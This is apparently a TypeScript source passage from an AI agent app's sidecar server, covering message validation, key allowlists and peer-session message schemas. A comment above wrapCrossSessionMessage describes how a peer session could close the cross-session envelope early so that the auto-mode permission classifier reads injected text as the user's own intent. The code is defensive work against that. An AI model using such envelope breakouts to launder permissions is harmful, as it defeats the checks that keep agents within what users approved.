/** Its twin for worker results: same addressing rule, different mode. */
function isDeliverableParentTaskNotification(command: QueuedCommand): boolean {
  return (
    command.mode === 'task-notification' &&
    command.agentId === undefined &&
    typeof command.value === 'string'
  )
}

/**
 * An absolute POSIX path appearing anywhere in an error string, optionally
 * wrapped in the quotes/brackets Node's `EACCES: … unlink '<path>'` messages
 * use. Requires a second `/` so a bare root token is not matched, and stops at
 * whitespace or a closing delimiter. A URL is not matched: it starts at its
 * scheme, not at a slash.
 */
const ABSOLUTE_PATH_PATTERN =
  /(^|[\s'"`([{<])(\/[^\s'"`)\]}>,]*\/[^\s'"`)\]}>,]*)/g

/** See `SidecarServer.sendError` — strip filesystem paths, then bound. */
function redactErrorMessage(message: string): string {
  const stripped = message.replace(
    ABSOLUTE_PATH_PATTERN,
    (_match, prefix: string) => `${prefix}<path>`,
  )
  return stripped.length > MAX_ERROR_MESSAGE_CHARS
    ? `${stripped.slice(0, MAX_ERROR_MESSAGE_CHARS)}…`
    : stripped
}

function promptText(prompt: AppSessionPrompt): string {
  if (typeof prompt === 'string') return prompt
  return prompt
    .flatMap(block => (block.type === 'text' ? [block.text] : []))
    .join('\n')
}

/**
 * The staged-row preview: `promptText(prompt).slice(0, maxChars)` without
 * building the fold first. A prompt may carry `MAX_PROMPT_BYTES` of text while
 * the preview keeps a few hundred characters of it, so folding the whole thing
 * on every snapshot build allocated the entire prompt to throw nearly all of it
 * away.
 *
 * It must agree with that fold exactly, so the separator is owned by "have I
 * passed a text block yet" rather than by the accumulator: image blocks are
 * dropped without a separator, and a text block that folds to nothing still
 * takes one. (The wire schema requires every text block to be non-empty, so
 * that last case is not reachable through `app.submit` today.)
 */
function promptPreviewText(prompt: AppSessionPrompt, maxChars: number): string {
  if (typeof prompt === 'string') return prompt.slice(0, maxChars)
  let out = ''
  let seenTextBlock = false
  for (const block of prompt) {
    if (block.type !== 'text') continue
    if (out.length >= maxChars) break
    if (seenTextBlock) out += '\n'
    seenTextBlock = true
    out += block.text.slice(0, maxChars - out.length)
  }
  return out
}

async function readGeneratedImageForPreview(
  filePath: string,
): Promise<Uint8Array | null> {
  const file = await open(filePath, 'r')
  try {
    const info = await file.stat()
    if (!info.isFile() || info.size > MAX_GENERATED_IMAGE_PREVIEW_BYTES) return null
    const bytes = Buffer.allocUnsafe(info.size)
    let offset = 0
    while (offset < bytes.length) {
      const read = await file.read(bytes, offset, bytes.length - offset, offset)
      if (read.bytesRead === 0) break
      offset += read.bytesRead
    }
    const overflow = Buffer.allocUnsafe(1)
    const extra = await file.read(overflow, 0, 1, offset)
    if (extra.bytesRead > 0) return null
    return bytes.subarray(0, offset)
  } finally {
    await file.close()
  }
}

function generatedImageToolUseIds(event: AppSessionEvent): string[] {
  if (event.type !== 'message' || event.message.type !== 'assistant') return []
  const content = event.message.message?.content
  if (!Array.isArray(content)) return []
  return content.flatMap(block =>
    typeof block === 'object' &&
    block !== null &&
    'type' in block &&
    block.type === 'tool_use' &&
    'name' in block &&
    block.name === 'GenerateImage' &&
    'id' in block &&
    typeof block.id === 'string'
      ? [block.id]
      : [],
  )
}

function generatedImageResult(event: AppSessionEvent): {
  toolUseId: string
  filePath: string
  mediaType: 'image/jpeg' | 'image/png' | 'image/webp'
} | null {
  if (event.type !== 'message' || event.message.type !== 'user') return null
  const content = event.message.message?.content
  if (!Array.isArray(content)) return null
  const toolUseResult = event.message.tool_use_result
  if (
    typeof toolUseResult !== 'object' ||
    toolUseResult === null ||
    Array.isArray(toolUseResult)
  ) {
    return null
  }
  const output = toolUseResult as Record<string, unknown>
  const filePath = output['filePath']
  const outputFormat = output['outputFormat']
  if (typeof filePath !== 'string') return null
  const mediaType =
    outputFormat === 'png'
      ? 'image/png'
      : outputFormat === 'jpeg'
        ? 'image/jpeg'
        : outputFormat === 'webp'
          ? 'image/webp'
          : null
  if (!mediaType) return null
  for (const block of content) {
    if (
      typeof block === 'object' &&
      block !== null &&
      'type' in block &&
      block.type === 'tool_result' &&
      'tool_use_id' in block &&
      typeof block.tool_use_id === 'string'
    ) {
      return { toolUseId: block.tool_use_id, filePath, mediaType }
    }
  }
  return null
}

/**
 * Narrow a host-minted error code to the closed union, so a caller matching on
 * `error.code` is matching a value the union actually contains. An unrecognised
 * code degrades to `internal_error` rather than being cast through.
 */
function hostRequestErrorCode(value: unknown): HostRequestErrorCode {
  return typeof value === 'string' &&
    (HOST_REQUEST_ERROR_CODES as readonly string[]).includes(value)
    ? (value as HostRequestErrorCode)
    : 'internal_error'
}

/**
 * What one `host.request` resolves to. Typed per verb so a caller narrows
 * against the verb it asked for; a local failure (`timeout`, `unavailable`)
 * arrives in the same closed shape as one main minted, so a caller has exactly
 * one thing to pattern-match and can never be left waiting.
 */
export type HostRequestOutcome<V extends HostRequestVerb> =
  | { ok: true; value: HostRequestValues[V] }
  | { ok: false; error: HostRequestError }

export type HostRequestOptions = {
  timeoutMs?: number
}

/**
 * PEER-SESSIONS §5 — the wrapping the decision records as WORK OWED: the tag
 * constant has existed in the engine with zero call sites, and this is its first
 * one. The auto-mode classifier's rule 8 treats anything so tagged as never user
 * intent, which is the whole point: a peer's request must not be able to lift a
 * boundary the peer could not lift itself (R6's permission-laundering rule).
 *
 * The ATTRIBUTE is escaped. The sender name is a pool word main stamped, so it
 * cannot contain a quote today, and escaping it is cheap insurance against that
 * ever changing.
 *
 * The BODY is not escaped, but the ENVELOPE'S OWN TAG in it is neutralized,
 * opening and closing. Verbatim, a body containing `</cross-session-message>`
 * closed the envelope early and put everything after it OUTSIDE the one marker
 * the auto-mode classifier keys on, so a peer could hand this session text the
 * classifier reads as the session's own — which is the permission laundering
 * R6 forbids, done from inside the thing built to prevent it. Escaping every
 * `<` instead would wreck the code and markup peers legitimately send, so only
 * this tag's name is touched and all other content stays readable. The same
 * situation on the other untrusted-content path is handled the same way, by
 * `quoteAsData` in `readPeerTool.ts`.
 */
const ENVELOPE_TAG_IN_BODY = new RegExp(`<(/?)(${CROSS_SESSION_MESSAGE_TAG})\\b`, 'gi')

function wrapCrossSessionMessage(from: string, text: string): string {
  const attribute = from
    .replaceAll('&', '&amp;')
    .replaceAll('"', '&quot;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
  const body = text.replace(ENVELOPE_TAG_IN_BODY, '&lt;$1$2')
  return `<${CROSS_SESSION_MESSAGE_TAG} from="${attribute}">\n${body}\n</${CROSS_SESSION_MESSAGE_TAG}>`
}

/** One app-owned inbound type's handler, as `SidecarServer.VERB_ROUTES` holds it. */
type VerbRoute = (
  server: SidecarServer,
  connection: Connection,
  message: unknown,
) => void

/**
 * Flatten `[types, handler]` families into one exact-key route map. A type
 * claimed by two families throws at module load rather than resolving by
 * declaration order: routing at the trust boundary must not depend on the order
 * the table happens to be written in.
 */
function buildVerbRoutes(
  families: ReadonlyArray<readonly [readonly string[], VerbRoute]>,
): ReadonlyMap<string, VerbRoute> {
  const routes = new Map<string, VerbRoute>()
  for (const [types, route] of families) {
    for (const type of types) {
      if (routes.has(type)) {
        throw new Error(`duplicate inbound route for message type ${type}`)
      }
      routes.set(type, route)
    }
  }
  return routes
}

/**
 * F10 — strict per-type key allowlist. The reused Zod schemas strip unknown
 * keys; this rejects a frame that carries any key not in the renderer-facing
 * contract, at every renderer-controlled level: the message itself,
 * `app.submit.options` (rejecting `options.uuid`, which is engine-identity), and
 * `permission.response.response` (rejecting host-only escalations the Zod schema
 * still accepts — `deny.interrupt`, `allow.updatedPermissions`). Returns an error
 * string, or null if the shape is clean. Type/field VALUES are still validated by
 * the Zod parse afterward; this only enforces "no extra keys".
 */
function checkStrictKeys(message: unknown): string | null {
  if (typeof message !== 'object' || message === null || Array.isArray(message)) {
    return 'message must be an object'
  }
  const obj = message as Record<string, unknown>
  const type = obj.type

  const allowedByType = new Map<string, Set<string>>([
    ['work.status', new Set(['type', 'requestId', 'forGeneration'])],
    ['diagnostics.get', new Set(['type'])],
    ['inline-command.get', new Set(['type', 'requestId'])],
    ['inline-command.start', new Set(['type', 'requestId', 'generation', 'source'])],
    ['inline-command.stop', new Set(['type', 'requestId', 'generation', 'runId'])],
    ['app.submit', new Set(['type', 'requestId', 'prompt', 'options'])],
    ['app.abort', new Set(['type', 'requestId', 'reason'])],
    ['permission.response', new Set(['type', 'requestId', 'response'])],
    // C2 (PERMISSION-BOUNDARY.md §3). NOTE: no `destination` key — scope is
    // pinned to `session` at the sidecar; a renderer that tries to send one
    // is rejected here.
    ['permission.setMode', new Set(['type', 'requestId', 'mode'])],
    // C5 (P4-20, ASK-USER-QUESTION-ANSWER.md). The renderer authors ONLY the
    // per-question `answers` (option indices + built-in "Other…" freeform); the
    // inner `{optionIndices, other}` shape is closed by the sidecar-local Zod
    // schema below (checkStrictKeys guards only top-level keys).
    ['askUserQuestion.answer', new Set(['type', 'requestId', 'answers'])],
    ['askUserQuestion.reply', new Set(['type', 'requestId', 'replies'])],
    ['askUserQuestion.dismiss', new Set(['type', 'requestId', 'toolUseId', 'questionIndex'])],
    ['notification.planApprove', new Set(['type', 'requestId', 'optionIndex'])],
    // Account lifecycle verbs are app-owned; see
    // `docs/migration/decisions/ACCOUNTS-OWNERSHIP.md` and
    // `docs/migration/decisions/SECURITY-MINIMUM.md`. Each key set is the exact
    // renderer-facing contract; anything else is rejected before the Zod parse.
    // Global management uses host workers; only pane switching is accepted here.
    ['account.switch', new Set(['type', 'requestId', 'accountId', 'provider', 'expectedLoginGeneration'])],
    ['account.profileDeleted', new Set(['type', 'requestId', 'accountId'])],
    [
      'account.profileSignedOut',
      new Set([
        'type',
        'requestId',
        'operationId',
        'accountId',
        'oldCredentialGeneration',
        'signedOutLifecycleGeneration',
        'outcome',
        'lifecycleState',
      ]),
    ],
    // P4-15 workspace-trust accept verb (app-owned; see WORKSPACE_TRUST_VERB_TYPES).
    // HC1: no path key — the sidecar trusts only its own spawn cwd.
    ['workspace.trust', new Set(['type', 'requestId'])],
    // P4-8b task-control STOP verb (app-owned; see TASK_CONTROL_VERB_TYPES). The
    // renderer authors ONLY the target taskId — any other key is rejected.
    ['task.stop', new Set(['type', 'requestId', 'taskId'])],
    // The terminal counterpart (CC-32 follow-up): same single renderer-authored
    // key, so a forged `evictAfter`/`retain` never reaches the engine's guards.
    ['task.dismiss', new Set(['type', 'requestId', 'taskId'])],
    // Terminal Ctrl+B parity. The sidecar chooses from its own live store, so
    // the renderer supplies no task id or task-state fields.
    ['task.background', new Set(['type', 'requestId'])],
    // The per-worker counterpart. One renderer-authored key, and it is a
    // `toolUseId` rather than a task id — see `TaskBackgroundOneMessage`. A
    // forged `taskId`/`isBackgrounded` key is rejected here before the Zod parse,
    // so the renderer can never name engine task state.
    ['task.background.one', new Set(['type', 'requestId', 'toolUseId'])],
    // Recovery targets name engine-held input, never renderer-authored payloads.
    // Explicit removal is separate from copying a saved input into a draft.
    ['prompt.recall', new Set(['type', 'requestId', 'recoveredPromptId', 'discard'])],
    // Force-send is bound to an engine-minted queued prompt id. Any attempt to
    // name a task, inject prompt content, or author queue priority is rejected.
    ['prompt.force', new Set(['type', 'requestId', 'promptId'])],
    // P4-24c composer run-control verbs (app-owned; see RUN_CONTROL_VERB_TYPES). The
    // renderer authors ONLY the value/selection — any other key is rejected.
    ['model.set', new Set(['type', 'requestId', 'model'])],
    ['effort.set', new Set(['type', 'requestId', 'effort'])],
    ['persistent.set', new Set(['type', 'requestId', 'active'])],
    ['fast.set', new Set(['type', 'requestId', 'active'])],
    // P4-6b session-action verbs (app-owned; see SESSION_ACTION_VERB_TYPES). The
    // renderer authors ONLY intent. Any other key is rejected fail-closed.
    ['session.rename', new Set(['type', 'requestId', 'title'])],
    ['session.export', new Set(['type', 'requestId'])],
    ['session.branch', new Set(['type', 'requestId'])],
    ['session.editFromMessage', new Set(['type', 'requestId', 'userMessageId'])],
    ['session.branchFromMessage', new Set(['type', 'requestId', 'userMessageId'])],
    // P4-29 — the renderer authors ONLY the tag name (empty string = remove).
    ['session.tag', new Set(['type', 'requestId', 'tag'])],
    // IDLE-PARK (decisions/IDLE-PARK.md §2/§6). Host-originated (no preload
    // channel forwards it), but on the closed allowlist as defence-in-depth. The
    // frame carries NO renderer-authored state — only `type` + `requestId`; any
    // other key is rejected before the sidecar-local Zod parse.
    ['app.park', new Set(['type', 'requestId'])],
    ['lid.work', new Set(['type', 'requestId', 'window'])],
    // P4-13 RemoteSettings verbs (app-owned; see REMOTE_VERB_TYPES).
    ['remoteSettings.bridgeToggle', new Set(['type', 'requestId', 'enable'])],
    ['remoteSettings.directConnect', new Set(['type', 'requestId', 'serverUrl'])],
    // P4-19 settings write verb (app-owned; see SETTINGS_VERB_TYPES). The exact
    // renderer-facing contract; any other key is rejected before the Zod parse.
    ['settings.setValue', new Set(['type', 'requestId', 'source', 'key', 'value'])],
    // Context-breakdown refresh (app-owned; see CONTEXT_BREAKDOWN_VERB_TYPES).
    // The renderer authors NOTHING but a correlation id: the analysis reads
    // engine-side session state only. Any other key is rejected fail-closed.
    ['context-breakdown.request', new Set(['type', 'requestId'])],
    // Load earlier messages (decisions/HISTORY-LOAD-EARLIER.md).
    // Renderer-parameterless by decision: the renderer authors NOTHING but a
    // correlation id, so there is no cursor, offset, count or path to forge.
    // The view anchor and truncation marker are main-authored: main
    // stamps them at `forward` from its OWN replay ring, dropping whatever the
    // renderer sent. Both are validated here too, because this is the trust
    // boundary (SECURITY-MINIMUM §2 R2). Neither steers the file or read budget;
    // the anchor is equality-compared against the sidecar's own read. Any OTHER key
    // is rejected fail-closed here, BEFORE the sidecar-local Zod parse.
    ['history.loadEarlier', new Set(['type', 'requestId', 'viewAnchorUuid', 'viewTruncated', 'viewId'])],
    // HOST-REQUEST-PLANE HR5 — the two MAIN-originated inbound kinds. No preload
    // channel forwards either one and no renderer can author one, but they are
    // on the closed allowlist all the same, because the sidecar is the trust
    // boundary and a main-side check is never sufficient on its own
    // (SECURITY-MINIMUM §2 R2). These are the ONLY two the amended Addendum
    // admits; a third is a re-opened ruling, not an addition.
    //
    // `host.result` answers a request THIS sidecar minted the id for, so an
    // unmatched id settles nothing and is dropped downstream. `peer.deliver`
    // carries main-stamped sender identity and an optional creation assignment.
    // The assignment is a reference, not authority without engine verification.
    ['host.result', new Set(['type', 'requestId', 'ok', 'value', 'error'])],
    ['workspace.handoff', new Set(['type', 'requestId', 'operationId', 'forGeneration', 'action', 'tipUuid', 'toolUseId', 'continuationId', 'cancelId', 'outcome', 'authorizationRevision', 'recoveryId'])],
    [
      'peer.deliver',
      new Set(['type', 'messageId', 'from', 'fromSessionId', 'text', 'assignment', 'untagged']),
    ],
    ['app.ping', new Set(['type', 'nonce'])],
  ])
  // `submitId` is admitted (SubmitOptions.submitId): the renderer's own
  // correlation id, which the sidecar answers with a `submit.result`. It is
  // renderer-authored, so it is bounded and type-checked by
  // `submitCorrelationSchema` below, and it authorizes nothing — unlike
  // `options.uuid`, which is engine identity and stays rejected.
  const allowedOptionKeys = new Set(['composer', 'isMeta', 'goalSnapshot', 'submitId', 'observedProposal'])
  // The renderer-facing permission contract (protocol.ts PermissionResponseInput)
  // exposes ONLY these keys. The reused Zod schema also accepts host-only
  // escalations (allow.updatedPermissions, deny.interrupt=true); the key and
  // variant checks here reject those before parsing.
  // `applySuggestions` (C1) is a renderer-facing key: an index selection among
  // the engine-minted suggestions, validated in validateSuggestionSelection.
  const allowedResponseKeys = new Set([
    'behavior',
    'updatedInput',
    'message',
    'applySuggestions',
    'acceptFeedback',
    'interrupt',
  ])

  // `Map.get`, not `key in obj` — an inherited key like "constructor" or
  // "toString" must NOT be treated as a known message type (it would also crash
  // a plain-object lookup by resolving to a prototype function).
  if (typeof type !== 'string') {
    return `unknown message type: ${String(type)}`
  }
  const allowed = allowedByType.get(type)
  if (!allowed) {
    return `unknown message type: ${type}`
  }
  for (const key of Object.keys(obj)) {
    if (!allowed.has(key)) {
      return `unexpected key "${key}" on ${type}`
    }
  }

  if (type === 'app.submit' && obj.options !== undefined) {
    if (typeof obj.options !== 'object' || obj.options === null || Array.isArray(obj.options)) {
      return 'options must be an object'
    }
    for (const key of Object.keys(obj.options)) {
      if (!allowedOptionKeys.has(key)) {
        return `unexpected key "${key}" on app.submit.options`
      }
    }
  }

  if (type === 'permission.response' && obj.response !== undefined) {
    if (
      typeof obj.response !== 'object' ||
      obj.response === null ||
      Array.isArray(obj.response)
    ) {
      return 'response must be an object'
    }
    for (const key of Object.keys(obj.response)) {
      if (!allowedResponseKeys.has(key)) {
        return `unexpected key "${key}" on permission.response.response`
      }
    }
    const response = obj.response as Record<string, unknown>
    if (Object.hasOwn(response, 'interrupt') &&
        (response.behavior !== 'deny' || response.interrupt !== false)) {
      return 'interrupt is only valid as false on a deny response'
    }
    if (response.behavior !== 'allow' && Object.hasOwn(response, 'acceptFeedback')) {
      return 'acceptFeedback is only valid on an allow response'
    }
  }

  return null
}

// Each session receives only a subset of these verbs. Build a validator once
// on first use so every engine needn't retain the entire control protocol.

/**
 * C2 — sidecar-LOCAL schema for `permission.setMode`
 * (PERMISSION-BOUNDARY.md §3). Deliberately NOT part of the engine's shared
 * `appClientMessageSchema` (the WS server shares that and has no handler for
 * this frame). The mode allowlist is the wire constant; the classifier-backed
 * `auto` availability check runs before this parse.
 */
const permissionSetModeMessageSchema = lazySchema(() => z.object({
  type: z.literal('permission.setMode'),
  requestId: z.string().min(1),
  mode: z.enum(PERMISSION_SET_MODE_MODES),
}))

/**
 * IDLE-PARK (decisions/IDLE-PARK.md §6) — sidecar-LOCAL schema for `app.park`.
 * App-owned, NOT part of the engine's shared `appClientMessageSchema`. The frame
 * carries no renderer-authored state — just a length-bounded `requestId` (like
 * every other renderer-controlled string); `checkStrictKeys` has already rejected
 * any key beyond `{type, requestId}`, so this parse only enforces the value types.
 */
const appParkMessageSchema = lazySchema(() => z.object({
  type: z.literal('app.park'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
}))

/**
 * Sidecar-LOCAL schema for `history.loadEarlier`
 * (decisions/HISTORY-LOAD-EARLIER.md §Shape). App-owned, NOT part of the
 * engine's shared `appClientMessageSchema`. The frame carries no
 * renderer-authored state beyond a length-bounded `requestId`, and
 * `checkStrictKeys` has already REJECTED (not stripped) any key beyond
 * `{type, requestId, viewAnchorUuid, viewTruncated}`. This parse enforces their
 * value types. Everything the read is bounded by — which file, how many bytes,
 * whether one is already running — is decided on this side of the boundary and
 * appears nowhere here.
 *
 * `viewAnchorUuid` is main-authored (see the allowlist comment above) and
 * optional: absent alone does not establish completeness. `viewTruncated`
 * retains main's loss evidence even without a message UUID. The anchor uses
 * the same uuid regex as the edit-from-message verbs, because it is only ever equality-compared against `randomUUID()` values
 * this sidecar read off its own transcript — anything else could never match,
 * so admitting it would buy nothing.
 */
const historyLoadEarlierMessageSchema = lazySchema(() => z.object({
  type: z.literal('history.loadEarlier'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  viewId: z.string().min(1).max(128).optional(),
  viewTruncated: z.literal(true).optional(),
  viewAnchorUuid: z
    .string()
    .regex(/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{0,12}$/i)
    .optional(),
}))

/**
 * HOST-REQUEST-PLANE HR5 — sidecar-LOCAL schemas for the two main-originated
 * inbound kinds. App-owned, NOT part of the engine's shared
 * `appClientMessageSchema` (the WS server shares that schema and has no handler
 * for either), and `checkStrictKeys` has already REJECTED any key outside the
 * closed sets above, so these parses enforce the VALUE types.
 *
 * `value` is validated PER VERB. The sidecar knows which verb each pending
 * request asked for, so the right schema is always available at the moment the
 * result lands; leaving it `z.unknown()` and telling callers to narrow was the
 * one inbound field on this plane with no schema behind it, and it handed every
 * tool the same runtime-narrowing chore plus a cast that hid the gap. HR5 says
 * an inbound kind gets a sidecar-local schema, and this is the rest of that.
 *
 * The shapes are structural only. `peers.list` in particular carries an
 * `engineSessionId` a reader joins into a transcript path, so it is checked to
 * be a string or null here rather than trusted from a frame; nothing downstream
 * has to re-derive that.
 */
const workspaceHandoffBase = lazySchema(() => ({ type: z.literal('workspace.handoff'), requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS), operationId: z.string().uuid(), forGeneration: z.string().uuid() }))
const workspaceHandoffSchema = lazySchema(() => z.union([
  z.object({ ...workspaceHandoffBase(), action: z.literal('verify'), tipUuid: z.string().uuid(), toolUseId: z.string().min(1).max(256) }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.literal('continue'), continuationId: z.string().uuid() }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.literal('status') }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.literal('cancel'), cancelId: z.string().uuid() }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.literal('settle'), outcome: z.enum(['failed', 'cancelled', 'uncertain']) }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.literal('release'), authorizationRevision: z.number().int().safe().positive() }).strict(),
  z.object({ ...workspaceHandoffBase(), action: z.enum(['prepare_recovery', 'cancel_recovery']), recoveryId: z.string().uuid() }).strict(),
]))

const hostResultEnvelopeSchema = lazySchema(() => z.object({
  type: z.literal('host.result'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  ok: z.boolean(),
  value: z.unknown().optional(),
  error: z
    .object({
      code: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
      message: z.string().max(MAX_TEXT_FIELD_CHARS),
    })
    .strict()
    .optional(),
}))

const peerNameSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))
const peerIdSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))

// Peer Announce uses the same bounded opaque-text contract as main; see the
// approved design/2026-10-17-peer-announce.md. No new inbound frame kind.
const peerNoticeSchema = lazySchema(() => z.unknown().transform((value, context) => {
  const notice = parsePeerNotice(value)
  if (notice) return notice
  context.addIssue({ code: 'custom', message: 'Invalid peer notice' })
  return z.NEVER
}))

const peerDescriptorSchema = lazySchema(() => z
  .object({
    name: peerNameSchema(),
    appSessionId: peerIdSchema(),
    engineSessionId: peerIdSchema().nullable(),
    status: z.enum(['live', 'parked', 'closed']),
    presence: z.enum(ACTIVITY_PRESENCES).optional(),
    // Main-stamped from the row's own run-controls snapshot. Bounded like every
    // other string on this plane and deliberately NOT checked against a known
    // model set: the engine passes unrecognised ids through so a new model works
    // the day it ships, and a check here would reject the next one the user
    // adopts while telling a reader nothing it cannot see for itself.
    model: z.string().min(1).max(MAX_TEXT_FIELD_CHARS).optional(),
    effort: z.string().min(1).max(MAX_TEXT_FIELD_CHARS).optional(),
    createdBy: z
      .object({ appSessionId: peerIdSchema(), name: peerNameSchema().nullable() })
      .strict()
      .optional(),
    title: z.string().max(MAX_TEXT_FIELD_CHARS).nullable(),
    lastActivity: z.number().finite(),
    detailsOmitted: z.literal(true).optional(),
    notice: peerNoticeSchema().optional(),
    noticeOmitted: z.literal(true).optional(),
  })
  .strict())

const peerDeliverOutcomeSchema = lazySchema(() => z.union([
  z.literal('queued_live'),
  z.literal('queued_wake'),
  ...PEER_DELIVER_REFUSAL_REASONS.map(reason => z.literal(`refused:${reason}` as const)),
]))

/** One schema per verb, keyed so the pending request selects its own. */
const HOST_RESULT_VALUE_SCHEMAS = {
  'browser.navigate': lazySchema(() => z.object({ url: z.string().max(8192) }).strict()),
  'browser.read': lazySchema(() => z.object({ url: z.string().max(8192), text: z.string().max(512 * 1024),
    snapshot: z.string().max(512 * 1024), truncated: z.boolean(), generation: z.number().int().nonnegative(),
    viewport: z.object({ width: z.number().int().nonnegative(), height: z.number().int().nonnegative(),
      horizontalOverflow: z.boolean() }).strict().optional(),
  }).strict()),
  'browser.screenshot': lazySchema(() => z.object({ data: z.string().max(MAX_BROWSER_RESULT_BYTES), mimeType: z.literal('image/png'),
    width: z.number().int().positive().max(4096), height: z.number().int().positive().max(4096) }).strict()),
  'browser.act': lazySchema(() => z.object({ url: z.string().max(8192), description: z.string().max(8192) }).strict()),
  'browser.describe': lazySchema(() => z.object({
    description: z.string().max(8192),
    url: z.string().max(8192),
    paneAtCheck: z.enum(BROWSER_PANE_AT_CHECK).optional(),
    sameOriginToken: z.string().regex(BROWSER_NAVIGATION_TOKEN).optional(),
  }).strict()),
  'peers.list': lazySchema(() => z.object({
    peers: z.array(peerDescriptorSchema()),
    nextCursor: z.string().min(1).max(MAX_HOST_REQUEST_ARG_CHARS).optional(),
    remainingPeers: z.number().int().safe().positive().optional(),
  }).strict()),
  'peer.announce': lazySchema(() => z.object({ postedAt: z.number().int().safe().min(0).max(8.64e15), saved: z.literal(false).optional() }).strict()),
  'peer.create': lazySchema(() => z
    .object({
      name: peerNameSchema(),
      appSessionId: peerIdSchema(),
      failedStep: z.enum(['ready', 'prompt']).optional(),
    })
    .strict()),
  'peer.deliver': lazySchema(() => z
    .object({ messageId: peerIdSchema(), outcome: peerDeliverOutcomeSchema() })
    .strict()),
  'peer.ack': lazySchema(() => z.object({ messageId: peerIdSchema() }).strict()),
  'workspaces.list': lazySchema(() => z.object({
    eligible: z.boolean(),
    workspaces: z.array(z.object({
      handle: z.string().uuid(),
      name: z.string().min(1).max(256),
      path: z.string().min(1).max(4096),
      aliases: z.array(z.string().min(1).max(160).refine(value => Array.from(value).length <= 80)).max(12).optional(),
      description: z.string().max(640).refine(value => Array.from(value).length <= 320).optional(),
      metadataWarning: z.string().min(1).max(256).optional(),
    }).strict()).max(128),
    nextCursor: z.string().uuid().optional(),
    remainingProjects: z.number().int().safe().positive().optional(),
  }).strict()),
  'workspace.jump': lazySchema(() => z.object({ operationId: z.string().uuid(), status: z.literal('accepted') }).strict()),
  'workspace.ready': lazySchema(() => z.object({ operationId: z.string().uuid(), status: z.enum(['ready', 'cancelled', 'settled']) }).strict()),
  'workspace.cancel': lazySchema(() => z.object({ operationId: z.string().uuid(), status: z.enum(['cancelled', 'not_accepted']) }).strict()),
  'workspace.transition.begin': lazySchema(() => z.object({ operationId: z.string().uuid() }).strict()),
  'workspace.transition.finish': lazySchema(() => z.object({ operationId: z.string().uuid() }).strict()),
} as const satisfies Record<HostRequestVerb, () => z.ZodType>

/**
 * `peer.deliver` — one routed peer message. Every field is main-stamped except
 * `text`, which is the only model-authored content that crosses; it is bounded
 * at main by `MAX_PEER_TEXT_BYTES` and re-bounded here because the sidecar does
 * not take main's word for a size any more than for anything else.
 *
 * There is no hop chain here: it had no consumer on this side, and an inbound
 * field nothing reads is boundary surface bought for nothing. The loop stop is
 * entirely main's (§4 step 2).
 *
 * `untagged` is the creation-prompt flag (PEER-SESSIONS §5). Optional, and
 * absent means TAGGED, which is the fail-closed direction: a message that
 * forgets the flag is wrapped and therefore judged by the auto-mode classifier
 * as never user intent, which is the conservative half of that rule.
 */
const peerDeliverMessageSchema = lazySchema(() => z.object({
  type: z.literal('peer.deliver'),
  messageId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  from: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  fromSessionId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  text: z.string().min(1).refine(
    value => new TextEncoder().encode(value).byteLength <= MAX_PEER_TEXT_BYTES,
    { message: 'text is too long' },
  ),
  assignment: z.object({ parentSessionId: z.uuid(), userMessageId: z.uuid() }).strict().optional(),
  untagged: z.boolean().optional(),
}))

/**
 * C5 (P4-20, ASK-USER-QUESTION-ANSWER.md) — sidecar-LOCAL schema for the
 * AskUserQuestion answer frame. App-owned, NOT part of the engine's shared
 * schema. Structural only: the renderer authors option INDICES + a bounded
 * "Other…" freeform string; the sidecar re-attaches the engine's own option
 * labels and re-reads the gated questions (handleAskUserQuestionAnswer), so the
 * semantic checks (index in range, cardinality vs multiSelect, question count)
 * are done against the LIVE pending request, never trusted from the frame. The
 * answer and note objects are `.strict()` so an extra nested key is
 * rejected, not stripped (checkStrictKeys guards only the top level).
 */
const askUserQuestionAnswerSchema = lazySchema(() => z
  .object({
    optionIndices: z.array(z.number().int().nonnegative()).max(MAX_ANSWER_QUESTIONS),
    other: z.string().max(MAX_QUESTION_ANSWER_CHARS).optional(),
    notes: z
      .array(z.object({
        optionIndex: z.number().int().nonnegative(),
        text: z.string().max(MAX_QUESTION_ANSWER_CHARS),
      }).strict())
      .max(MAX_ANSWER_QUESTIONS)
      .optional(),
  })
  .strict())

const planApproveMessageSchema = lazySchema(() => z.object({
  type: z.literal('notification.planApprove'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  optionIndex: z.number().int().min(0).max(PLAN_APPROVE_OPTIONS.length - 1),
}).strict())

const askUserQuestionAnswerMessageSchema = lazySchema(() => z.object({
  type: z.literal('askUserQuestion.answer'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  answers: z.array(askUserQuestionAnswerSchema()).min(1).max(MAX_ANSWER_QUESTIONS),
}))

/**
 * Sidecar-local account schemas are app-owned and follow
 * `docs/migration/decisions/ACCOUNTS-OWNERSHIP.md` plus the
 * `docs/migration/decisions/SECURITY-MINIMUM.md` account redaction/stale-target
 * rules. Structural validation is shape + bounds; business rules are
 * re-checked against the live engine pool in the domain (T6), never trusted
 * from the frame. `requestId`/`accountId` are length-bounded strings.
 * Host sign-out invalidations carry the expected credential generation.
 */
const accountRequestIdSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))
const accountIdSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))
const accountCredentialGenerationSchema = lazySchema(() => z
  .number()
  .int()
  .nonnegative()
  .max(Number.MAX_SAFE_INTEGER))

const accountVerbMessageSchema = lazySchema(() => z.object({
  type: z.literal('account.switch'),
  requestId: accountRequestIdSchema(),
